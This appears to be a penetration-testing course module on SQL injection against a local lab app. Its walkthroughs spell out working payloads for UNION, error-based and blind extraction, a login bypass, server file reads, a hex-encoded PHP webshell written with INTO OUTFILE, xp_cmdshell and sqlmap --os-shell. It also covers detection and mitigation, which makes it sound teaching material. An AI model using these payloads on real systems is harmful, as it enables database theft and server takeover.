# SQL Injection Attacks

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 07 · Level 200 (OSCP)

> Official description: *Master the art of manipulating databases through SQL injections to extract
> sensitive information, compromise backend systems, and escalate your privileges.*

Module 05 taught you to *read* a web application, and Module 06 walked you through the common
injection and access-control flaws. SQL injection (SQLi) earns its own module because it is the
single highest-value web bug on the OSCP exam and in real engagements: one unquoted parameter can
hand you the entire user table, the password hashes behind the login you could not brute force, the
contents of files on the database server, and — when the database is misconfigured — a shell on the
box. This module is about *method*: how to find the injection point, how to prove it, how to choose
the right extraction technique for what the page will tell you, and how to escalate from "I can read
one column" to "I have code execution." We assume the prerequisites and the Module 05–06 material
(HTTP, proxies, how a query is built from a request) and focus on technique.

The mental model to carry through the whole module: **your input is being pasted into a sentence the
database will execute.** Everything else — error-based, UNION, boolean-blind, time-blind, stacked
queries, `INTO OUTFILE` — is just a different way to finish that sentence so the database does, or
reveals, something it should not. The first job on every parameter is therefore to work out *how*
your input is being pasted in (number? single-quoted string? inside `LIKE`?) and *what the page will
tell you back* (data? an error? only a yes/no? nothing but timing?). Those two answers pick your
technique.

## Learning objectives

By the end of this module you should be able to:

1. **Identify and confirm** a SQL injection point in a numeric or string parameter, determine the
   injection context (quoting and surrounding syntax), and recover the query's column count.
2. **Perform in-band extraction** with both **error-based** and **UNION-based** techniques, and use
   `information_schema` (MySQL/MSSQL) or the `pg_catalog`/`information_schema` views (PostgreSQL) to
   enumerate databases, tables and columns.
3. **Perform blind extraction** with **boolean-based** and **time-based** techniques, and script a
   character-by-character exfiltration to recover data (such as a password hash) when the page returns
   no data and no errors.
4. **Bypass authentication** by rewriting a login query's `WHERE` clause, and explain why the fix is
   parameterisation rather than input filtering.
5. **Escalate beyond the database**: read server-side files with `LOAD_FILE` (MySQL), and achieve
   **remote code execution** by writing a webshell with `INTO OUTFILE` where `FILE` privilege and a
   shared/writable webroot allow it.
6. **Drive `sqlmap`** to automate detection and extraction safely against a scoped target, and read its
   output critically — plus describe how defenders **detect and prevent** every technique above.

## Background

### How a query becomes an injection

A server-side page builds a SQL statement by gluing strings together. The Acme Store product page in
this module's lab does exactly this (PHP, `mysqli`):

```php
$id  = $_GET['id'];
$sql = "SELECT id, name, description, price FROM products WHERE id = $id";
```

Request `?id=1` and the database runs `... WHERE id = 1`. Request `?id=1 OR 1=1` and it runs
`... WHERE id = 1 OR 1=1` — your text became *syntax*, not *data*. That is the whole vulnerability.
The only defence that actually works is to stop gluing: send the query and the data on separate
channels (a **prepared statement** with bound parameters), so `1 OR 1=1` can only ever be a value.

### The two questions that pick your technique

```
            +-----------------------------------------------+
            |  1. How is my input embedded? (the CONTEXT)   |
            +-----------------------------------------------+
            |  numeric:   WHERE id = [HERE]                 |
            |  string:    WHERE name = '[HERE]'             |
            |  LIKE:      WHERE name LIKE '%[HERE]%'        |
            |  ...each needs a different "break out" prefix |
            +-----------------------------------------------+
                                  |
            +-----------------------------------------------+
            |  2. What does the page give back? (the ORACLE)|
            +-----------------------------------------------+
            |  data on screen ........ UNION / error-based  |  IN-BAND
            |  a DB error on screen ... error-based         |  IN-BAND
            |  only true/false ........ boolean-blind       |  BLIND
            |  only timing ............ time-blind          |  BLIND
            |  a second channel ....... out-of-band (OOB)   |
            +-----------------------------------------------+
```

- **In-band** (a.k.a. classic): the results come back on the same page. Fastest. Use UNION when the
  page renders query output; use error-based when the page prints database error text.
- **Blind**: the page's content does not change with your data, but *something observable* does — a
  "found/not found" message (boolean) or the response time (time-based). You ask the database one
  yes/no question per request and reconstruct the data bit by bit. Slow; script it.
- **Out-of-band**: the database is made to reach out (DNS/HTTP) to you. Useful when there is no visible
  oracle at all; out of scope for this lab but named so you recognise it.

### DBMS dialects differ — know which one you are hitting

The injection concept is universal, but the syntax is not. You must fingerprint the backend early,
because the function you need (string concat, version, sleep, metadata) is spelled differently in
each. The three you will meet most on the OSCP are MySQL/MariaDB, Microsoft SQL Server, and
PostgreSQL:

| Need | MySQL / MariaDB | Microsoft SQL Server | PostgreSQL |
|------|-----------------|----------------------|------------|
| Version | `@@version` / `version()` | `@@version` | `version()` |
| Current user | `current_user()` | `SYSTEM_USER` | `current_user` |
| Current DB | `database()` | `DB_NAME()` | `current_database()` |
| Comment to EOL | `-- ` (needs trailing space), `#` | `--` | `--` |
| String concat | `CONCAT(a,b)`, `CONCAT_WS()` | `a + b`, `CONCAT()` | `a \|\| b` |
| Combine many rows | `GROUP_CONCAT(col)` | `STRING_AGG(col,',')` (2017+) | `STRING_AGG(col,',')` |
| Substring | `SUBSTRING(s,pos,len)` | `SUBSTRING(s,pos,len)` | `SUBSTRING(s FROM pos FOR len)` |
| ASCII of char | `ASCII()` / `ORD()` | `ASCII()` | `ASCII()` |
| Time delay | `SLEEP(5)` | `WAITFOR DELAY '0:0:5'` | `pg_sleep(5)` |
| Stacked queries | usually **no** via `mysqli` | **yes** (`;`) | **yes** (`;`) |
| Metadata | `information_schema` | `information_schema` / `sys.*` | `information_schema` / `pg_catalog` |
| Read file | `LOAD_FILE()` (+FILE priv) | `OPENROWSET`/`BULK` (perms) | `pg_read_file()` (superuser) |
| Write file | `INTO OUTFILE` (+FILE priv) | `xp_cmdshell` for RCE direct | `COPY ... TO` (superuser) |

Two consequences matter immediately. First, **stacked queries** (`; DROP TABLE ...`) are what let
MSSQL/PostgreSQL run *entirely new* statements through one injection, including enabling
`xp_cmdshell` on MSSQL — but the common PHP `mysqli_query` path to MySQL executes only one statement,
so you normally cannot stack there. Second, **file and OS access** is a privilege question: MySQL
needs the `FILE` privilege and a permissive `secure_file_priv`; PostgreSQL's file functions need
superuser; MSSQL's `xp_cmdshell` needs `sysadmin` (or specific grants). Enumerate the current user's
privileges before you reach for these.

## Technique walkthroughs

All commands below run from the Kali container against the lab target `http://pen200-m07-web/`
(from your host, `http://127.0.0.1:8080/`). Replace nothing with a real-world host.

### 1. Finding and confirming an injection point

Start by perturbing the parameter and watching for a *change in behaviour*. For the numeric product
parameter:

```bash
curl -s 'http://pen200-m07-web/product.php?id=1'          # baseline: one product
curl -s 'http://pen200-m07-web/product.php?id=1-0'        # still 1 -> arithmetic ran: numeric
curl -s "http://pen200-m07-web/product.php?id=1'"         # a quote -> SQL syntax error shown
```

The classic confirmation pair is the **boolean differential**: a condition that is always true should
behave like the baseline, one that is always false should not.

```bash
curl -s 'http://pen200-m07-web/product.php?id=1 AND 1=1'  # true  -> product shows
curl -s 'http://pen200-m07-web/product.php?id=1 AND 1=2'  # false -> no rows
```

For a **string** context (the search page) you first have to break out of the quote. `widget' AND
'1'='1` keeps the quoting balanced and returns results; `widget' AND '1'='2` does not. If a bare quote
triggers an error on one page and not another, that tells you which pages quote your input.

> **Context first, always.** The single most common beginner mistake is firing a numeric payload at a
> string parameter (or vice versa). Confirm the context — number vs `'...'` vs `LIKE '%...%'` — before
> anything else; it decides the prefix (`'`, `')`, none) and the comment you need to neutralise the
> rest of the query (`-- ` or `#`).

### 2. Error-based extraction

When the page prints the database's error text, you can make the error *contain your data*. The lab
product page prints `mysqli_error()` verbatim. First just read what a broken query tells you:

```bash
curl -s "http://pen200-m07-web/product.php?id=1'" | grep -i error
# -> You have an error in your SQL syntax; ... near ''' ...  (confirms MySQL + string leaks)
```

To weaponise it on MySQL, a reliable error-based primitive is `EXTRACTVALUE`, which echoes an invalid
XPath that you build from a subquery:

```bash
curl -s "http://pen200-m07-web/product.php?id=1 AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))"
# -> XPATH syntax error: '~8.0.40'
```

The `0x7e` is a literal `~` so you can spot where your data starts. Swap `version()` for any scalar
subquery (`database()`, `current_user()`, a value from a table) to leak it in the error string. Error-
based is invaluable when the page shows errors but does *not* render query results, so UNION has
nowhere to land.

### 3. UNION-based extraction

`UNION SELECT` welds a second result set onto the first, so the page renders *your* rows. Two
prerequisites: the column **count** must match, and the columns you want to display must be of a
compatible (usually string) type.

Find the column count with `ORDER BY`, increasing until it errors:

```bash
curl -s 'http://pen200-m07-web/product.php?id=1 ORDER BY 4' | grep -i error   # ok
curl -s 'http://pen200-m07-web/product.php?id=1 ORDER BY 5' | grep -i error   # Unknown column '5' -> 4 columns
```

Then map which columns are displayed. Use a row that returns nothing from the original query
(`id=0` or a negative id) so only your UNION row shows:

```bash
curl -s 'http://pen200-m07-web/product.php?id=0 UNION SELECT 1,2,3,4'
# -> table prints  2 | 3 | 4   (so columns 2,3,4 are rendered; put your data there)
```

Now extract. Identify the environment, then walk the metadata:

```bash
# who/where am I
curl -s 'http://pen200-m07-web/product.php?id=0 UNION SELECT 1,version(),database(),current_user()'

# list tables in the current database (GROUP_CONCAT folds many rows into one string)
curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,GROUP_CONCAT(table_name SEPARATOR 0x0a),3,4 \
  FROM information_schema.tables WHERE table_schema=database()"

# list columns of the 'secrets' table
curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,GROUP_CONCAT(column_name SEPARATOR 0x0a),3,4 \
  FROM information_schema.columns WHERE table_name=0x73656372657473"   # 'secrets' as hex

# read the data
curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,CONCAT_WS(0x3a,name,value),3,4 FROM secrets"
# -> union_flag:FLAG-UNION-3b8d16f0
```

Note the hex trick (`0x73656372657473`): passing strings as hex avoids quotes entirely, which sidesteps
quote-filtering and quoting-context headaches. `WHERE table_schema=database()` keeps the output to the
app's own schema instead of dumping every system table.

**On PostgreSQL** the same flow uses the dialect from the table above. Against the lab report page
(two columns):

```bash
curl -s "http://pen200-m07-web/report.php?region=none' UNION SELECT version(),current_user::text--+"
curl -s "http://pen200-m07-web/report.php?region=none' UNION SELECT table_name::text,'x' FROM information_schema.tables--+"
curl -s "http://pen200-m07-web/report.php?region=none' UNION SELECT label,token FROM report_secrets--+"
# -> pg_flag | FLAG-PGSQL-7e21c6b8
```

The differences you can feel here: the string break-out `'`, the `--+` comment (URL-encoded trailing
space), no `@@version`, `||` instead of `CONCAT()` if you need to join columns, and PostgreSQL's
**strict UNION type matching** — metadata columns are the `name`/`sql_identifier` type, so you cast
them with `::text` to match the `varchar` columns of the original query (MySQL coerces silently; Postgres
does not).

### 4. Authentication bypass

A login checks `WHERE username='$u' AND password_hash='$p'`. If you can rewrite that clause so it is
true for the admin row regardless of the password, you are in. Comment out the password check:

```
username:  admin'-- -
password:  (anything)
```

The query becomes `... WHERE username='admin'-- -' AND password_hash='...'` — everything after `-- ` is
a comment, so only `username='admin'` is evaluated and the admin row returns. (The lab's dashboard then
prints `FLAG-AUTHBYPASS-9f2c4a7e`.) Where you do not know a username, `' OR 1=1-- -` returns the first
row in the table, which is frequently an admin. The lesson for the report: the fix is a **prepared
statement**, never "escape quotes" or "ban the word OR" — filtering is routinely bypassed
(`oorr`, comments, encoding), parameterisation is not.

### 5. Blind extraction (boolean and time-based)

The search page is blind: it only ever says "Products found." or "No products found.", and shows no
errors. That single bit is enough. The idea is to ask questions whose truth you can read from the
page, then binary-search each character.

**Boolean oracle.** `widget` matches, so inject a condition after it and watch whether the match
survives:

```bash
# TRUE  -> "Products found."
curl -s "http://pen200-m07-web/search.php?q=widget%25' AND 1=1-- -"
# FALSE -> "No products found."
curl -s "http://pen200-m07-web/search.php?q=widget%25' AND 1=2-- -"
```

(`%25` is an encoded `%`, closing the `LIKE '%...%'` wildcard cleanly.) Now ask about data. To recover
the admin's MD5 password hash one character at a time:

```bash
# is the 1st char of admin's hash greater than ASCII 0x37 ('7')?  binary-search 0x30-0x66
curl -s "http://pen200-m07-web/search.php?q=widget%25' AND \
  ASCII(SUBSTRING((SELECT password_hash FROM users WHERE username=0x61646d696e),1,1))>0x37-- -"
```

"Products found." means true. Doing this by hand is madness past a few characters, so script it (see
`answers/blind_exfil.py`). The hash you recover is `2d65c509dae7eac873ad1449afb5b1c6`; feeding it to
`hashcat -m 0` cracks it offline — the point being that blind SQLi against a weak hash still ends in a
plaintext credential.

**Time-based oracle.** When even the boolean differential is invisible (same page either way), make
*truth cost time*. `SLEEP()` only runs when its branch is reached:

```bash
# ~5s delay iff the condition is true (MySQL)
time curl -s "http://pen200-m07-web/search.php?q=widget%25' AND IF(1=1,SLEEP(5),0)-- -"
time curl -s "http://pen200-m07-web/search.php?q=widget%25' AND IF(1=2,SLEEP(5),0)-- -"
```

The same logic ports across dialects by swapping the delay function: `WAITFOR DELAY '0:0:5'` on MSSQL,
`pg_sleep(5)` on PostgreSQL (e.g. `...'||(SELECT CASE WHEN (condition) THEN pg_sleep(5) ELSE pg_sleep(0) END)--`).
Time-based is the slowest and noisiest technique and is sensitive to network jitter — always calibrate
with a known-true and known-false request and use a generous threshold.

### 6. Reading files from the database server (MySQL `LOAD_FILE`)

If the DB user has the `FILE` privilege and `secure_file_priv` permits it, MySQL can read server-side
files into a query result. Check the privilege first, then read:

```bash
# confirm FILE privilege and the secure_file_priv setting
curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,GROUP_CONCAT(privilege_type),3,4 \
  FROM information_schema.user_privileges"                 # look for FILE
curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,@@secure_file_priv,3,4"   # empty = read/write anywhere

# read a file on the DB host
curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,LOAD_FILE('/opt/db_flag.txt'),3,4"
# -> FLAG-FILEREAD-c41a7e92
```

`LOAD_FILE` is also how you grab `/etc/passwd`, app config files with DB credentials, SSH keys, and so
on — scoped, of course, to a lab you own. A `NULL` result usually means the privilege is missing, the
path is wrong, the file is not world-readable by the mysqld user, or `secure_file_priv` is restricting
you.

### 7. Remote code execution via SQLi (`INTO OUTFILE` webshell)

The same `FILE` privilege can **write**. Classic MySQL RCE writes a PHP webshell into a directory the
web server serves, then you call it over HTTP. This needs three things to line up: `FILE` privilege,
permissive `secure_file_priv`, and a webroot path the mysqld process can write to (in the lab, the
`uploads/` directory is a volume shared between the database and web containers). Write the shell:

```bash
curl -s "http://pen200-m07-web/product.php?id=0 UNION SELECT 1,\
0x3c3f706870206563686f20273c7072653e273b2073797374656d28245f4745545b2763275d293b203f3e,3,4 \
INTO OUTFILE '/var/www/html/uploads/s.php'"
```

The hex blob is `<?php echo '<pre>'; system($_GET['c']); ?>` — passing the payload as hex avoids quotes
entirely. Then drive it:

```bash
curl -s 'http://pen200-m07-web/uploads/s.php?c=id'
curl -s 'http://pen200-m07-web/uploads/s.php?c=cat%20/flag.txt'
# -> FLAG-RCE-5d93b0a4
```

From that webshell you would normally upgrade to a reverse shell (Module 08 onward). Where stacked
queries are available — MSSQL especially — RCE is often more direct: enable and call `xp_cmdshell`
(`EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;
EXEC xp_cmdshell 'whoami';`). Know both paths; the exam has shown both shapes.

### 8. Automating with sqlmap

`sqlmap` automates detection and extraction. Use it *after* you understand the manual flow, and only
against your scoped target. Point it at a request and let it fingerprint:

```bash
# detect + fingerprint a GET parameter
sqlmap -u 'http://pen200-m07-web/product.php?id=1' --batch --banner

# enumerate, then dump a table
sqlmap -u 'http://pen200-m07-web/product.php?id=1' --batch --dbs
sqlmap -u 'http://pen200-m07-web/product.php?id=1' --batch -D acmestore --tables
sqlmap -u 'http://pen200-m07-web/product.php?id=1' --batch -D acmestore -T users --dump

# a POST login form: save the request from Burp to a file, let sqlmap read it
sqlmap -r login.req --batch -p username

# read a file / attempt an OS shell (needs the privileges discussed above)
sqlmap -u 'http://pen200-m07-web/product.php?id=1' --batch --file-read=/opt/db_flag.txt
sqlmap -u 'http://pen200-m07-web/product.php?id=1' --batch --os-shell
```

Useful flags: `--level`/`--risk` widen what it tries (default 1/1 is conservative); `--technique=BEUSTQ`
restricts techniques; `--dbms=mysql` skips guessing; `--threads` speeds extraction; `--tamper=` applies
evasion scripts against a WAF; `--dump-all` grabs everything (noisy — rarely what you want). Always read
*why* sqlmap says a parameter is injectable: it tells you the technique and payload, which is exactly
what you must reproduce by hand in an OSCP report.

## Tools reference

| Tool | Purpose | Key flags | One-line example |
|------|---------|-----------|------------------|
| `sqlmap` | Automated SQLi detection/exploitation | `-u`, `-r`, `-p`, `--dbs/--tables/--dump`, `--technique`, `--level/--risk`, `--os-shell`, `--file-read`, `--tamper` | `sqlmap -u 'http://t/p.php?id=1' --batch --dbs` |
| `curl` | Manual payload delivery & diffing | `-s`, `-G --data-urlencode`, `-b/-c` (cookies), `-d` (POST) | `curl -s 'http://t/product.php?id=0 UNION SELECT 1,2,3,4'` |
| Burp Suite / ZAP | Intercept, edit, repeat requests; save `.req` for sqlmap | Repeater, Intruder, "copy to file" | drive the login POST, then `sqlmap -r login.req` |
| `hashcat` / `john` | Crack hashes recovered via SQLi | `-m 0` (MD5), `-m 100` (SHA1), wordlist/rules | `hashcat -m 0 hash.txt rockyou.txt` |
| `xxd` / `hexdump` | Build/verify hex-encoded payloads | `-p` (plain), `-r` (reverse) | `echo -n "<?php ...?>" \| xxd -p \| tr -d '\n'` |
| `mysql` / `psql` | Sanity-check queries against your own DB | `-h -u -p` / `-h -U` | `mysql -h db -uwebuser -pwebpass acmestore` |

## Common pitfalls

- **Wrong context.** Numeric payloads on string parameters and vice versa. Confirm quoting first;
  it decides your prefix and whether you even need a comment.
- **Comment that eats too much — or too little.** On MySQL, `--` needs a trailing space; use `-- -` or
  `#` (URL-encode `#` as `%23`). Forgetting the space is the number-one "why is my payload erroring"
  cause.
- **URL-encoding.** `+` becomes a space, `&` splits parameters, `#` truncates, `%` is special. Encode
  payloads (`--data-urlencode`, or encode by hand) or you will debug the browser, not the database.
- **UNION column mismatch.** Wrong count → error; right count but wrong types → "illegal mix of
  collations" or a type error. Find the count with `ORDER BY`, then use `NULL`s or `1,2,3` to map
  displayable string columns.
- **Dumping everything.** `UNION SELECT * FROM information_schema.tables` without
  `WHERE table_schema=database()` buries the one table you want under hundreds of system rows. Scope it.
- **`LOAD_FILE` returns NULL and you assume "no injection".** It usually means missing `FILE` privilege,
  a restrictive `secure_file_priv`, a non-world-readable file, or a bad path — not a dead injection.
- **Time-based with no calibration.** Network jitter looks like a true/false flip. Always baseline a
  known-true and known-false request and pick a delay well above normal latency.
- **Reaching for sqlmap blind.** Running sqlmap before you understand the parameter wastes time (and on
  the exam you still must *explain* the vector). Prove it by hand, then automate.
- **Destructive payloads.** `OR 1=1` in an `UPDATE`/`DELETE`-backed endpoint, or careless stacked
  queries, can modify or destroy data. In a real test this is out of scope without permission — know
  what statement your input lands in.

## Detection and mitigation

**The one real fix: parameterised queries (prepared statements).** Separate code from data so input can
never change query structure. Every language has it — PHP PDO `prepare()`/`bindValue()`, Python DB-API
`execute(sql, params)`, Java `PreparedStatement`, .NET `SqlParameter`. ORMs help *only* when you use
their parameter binding and avoid raw-string query builders. Input validation (allow-lists, type casts
like forcing `id` to an integer) and output encoding are useful defence-in-depth, but **escaping/
blocklisting is not a substitute** — it is bypassable; parameterisation is not.

**Least privilege, so a successful injection is contained.** The application's DB account should have
only the rights it needs: no `FILE` privilege (kills `LOAD_FILE`/`INTO OUTFILE`), not `sysadmin`/
superuser (kills `xp_cmdshell` and `pg_read_file`), ideally read-only where the feature allows, and no
access to schemas it does not use. Set MySQL `secure_file_priv` to a harmless directory (or disable file
I/O), disable `xp_cmdshell` on MSSQL, and do not run the DB service as root/Administrator. In the lab,
every file-read and RCE step depended on `webuser` holding `FILE` and `secure_file_priv` being empty —
remove either and those attacks die.

**Detection and monitoring.**
- **WAF** (ModSecurity + OWASP CRS, or a cloud WAF) blocks and logs common SQLi signatures. Treat it as
  a speed bump and an alerting source, not a fix — tamper scripts and novel encodings get past rules.
- **Log and alert on database errors surfaced to users** — a spike in SQL syntax errors, or responses
  containing strings like `SQL syntax`, `EXTRACTVALUE`, `UNION SELECT`, `information_schema`, or
  `SLEEP(`/`WAITFOR`/`pg_sleep`, is a strong injection indicator. Never show raw DB errors to clients in
  production (the error-based technique dies without them); log them server-side instead.
- **Watch for the behavioural tells**: many near-identical requests to one parameter differing only in a
  comparison or `SUBSTRING` index (boolean/time blind or a tool like sqlmap), long or bursty response
  times on one endpoint (time-based), or a sudden `INTO OUTFILE`/new file in the webroot (RCE attempt).
- **Database activity monitoring / query logging** catches `UNION`, stacked statements, and
  `xp_cmdshell` invocation at the source, where application-layer filtering cannot see them.
- Map to **MITRE ATT&CK** for reporting: Exploit Public-Facing Application (**T1190**), and where the
  chain reaches a shell, Command and Scripting Interpreter (**T1059**).

## Key takeaways

- SQLi is your input becoming SQL *syntax*. Every technique is just a different way to finish the
  injected statement.
- Two questions pick the technique: **how is my input embedded** (context/quoting) and **what does the
  page reveal** (data, error, boolean, timing).
- In-band (UNION/error) is fastest; blind (boolean/time) needs one yes/no per request and must be
  scripted; know which oracle each page gives you.
- `information_schema` is the universal map of the database; learn to walk it to enumerate schemas,
  tables and columns.
- Escalation beyond data — file read and RCE — is a **privilege** question: MySQL `FILE` +
  `secure_file_priv`, MSSQL `sysadmin`/`xp_cmdshell`, PostgreSQL superuser.
- Dialects differ (version, concat, sleep, stacked queries); fingerprint the DBMS before you pick
  syntax.
- Automate with sqlmap only after you can do it by hand — you must reproduce and explain the vector.
- The fix is **parameterised queries plus least privilege**; filtering and WAFs are defence-in-depth,
  not a cure.

## Further reading

- OWASP, *SQL Injection Prevention Cheat Sheet* and *Testing for SQL Injection (WSTG-INPV-05)* —
  <https://cheatsheetseries.owasp.org/> , <https://owasp.org/www-project-web-security-testing-guide/>
- OWASP Top 10 2021 **A03:2021 – Injection** — <https://owasp.org/Top10/A03_2021-Injection/>
- PortSwigger Web Security Academy, *SQL injection* learning path (free labs) —
  <https://portswigger.net/web-security/sql-injection>
- MITRE **CWE-89** (Improper Neutralization of Special Elements used in an SQL Command) —
  <https://cwe.mitre.org/data/definitions/89.html>
- MITRE ATT&CK **T1190** Exploit Public-Facing Application; **T1059** Command and Scripting Interpreter.
- `sqlmap` user manual / wiki — <https://github.com/sqlmapproject/sqlmap/wiki>
- Vendor SQL references: MySQL `information_schema` and string functions; PostgreSQL `information_schema`
  and `pg_catalog`; Microsoft SQL Server system views and `xp_cmdshell` documentation.
- DVWA (<https://github.com/digininja/DVWA>) — a freely licensed, locally hosted app with graded SQLi
  (and blind SQLi) modules for extra practice alongside this lab.
